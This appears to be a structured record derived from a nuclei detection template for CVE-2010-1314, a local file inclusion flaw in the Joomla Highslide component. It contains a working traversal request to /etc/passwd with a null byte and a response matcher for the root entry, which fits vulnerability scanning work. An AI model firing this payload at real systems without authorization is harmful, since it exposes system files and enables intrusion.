# Slot: fde3feb59eed5536
## Domain
security/nuclei/medium

## Invariant
Joomla! Component Highslide 1.5 - Local File Inclusion

## Context
tags: cve, cve2010, lfi, edb, packetstorm, joomla, joomlanook, vuln
cwe: CWE-22
provenance: nuclei-templates/http/cves/2010/CVE-2010-1314.yaml

## Actions
- mimic:http_request method=GET paths=['{{BaseURL}}/index.php?option=com_hsconfig&controller=../../../../../../../../../../etc/passwd%00']

## Gate
- regex part=body values=['root:.*:0:0:'] cond=or
- status part=body values=[200] cond=or

## Embedding
3usC/x7w/wMD+hEFBgP5BP0QAwL2Agj6APr38gPFDP0B/QUH7/QBBAEO+AL08AsBBwMJ5PYEB/4PD/QT/AbPFAgL+PT6CvMFBCQLAQ4F+/v2+PgABwMKEgv1/OYU9+oLCPb4f+X9+v0ICwL1DvwH+ATrBekB/fsECAYR+QgFCAoREvgLB/79+vsIDf7z+vn0DBHoEfbv/Qv4Ev78AgX6AwnuBSjv2/cQCvz0DwX3Bf/+IAQNA/vxCwL08/0CCeD4AfsR9vX1E+MnFf0R5/MH5/fp8v0QCun87B4UBPMK75QECPrw9goD+wYjAeri/QH++fUM//fqBAsHNxMF6BIPDfH/8/MTBgj5+wPeCvUMABPx+AjvGxXw/vv8/wgED/UNDxIBH/rvHQEDAQ///wYODP4O//kB9eYS/gXzAPwN/6z8D/7yCAXi6wf7DP7y+wsFExf8+A88B/IM6vv69/IOEgIRDwP+EfvuHO0C++D18w7zCwT9DA4HCP7w/wjzCgzw

## Metadata
- source: marked
- severity: medium
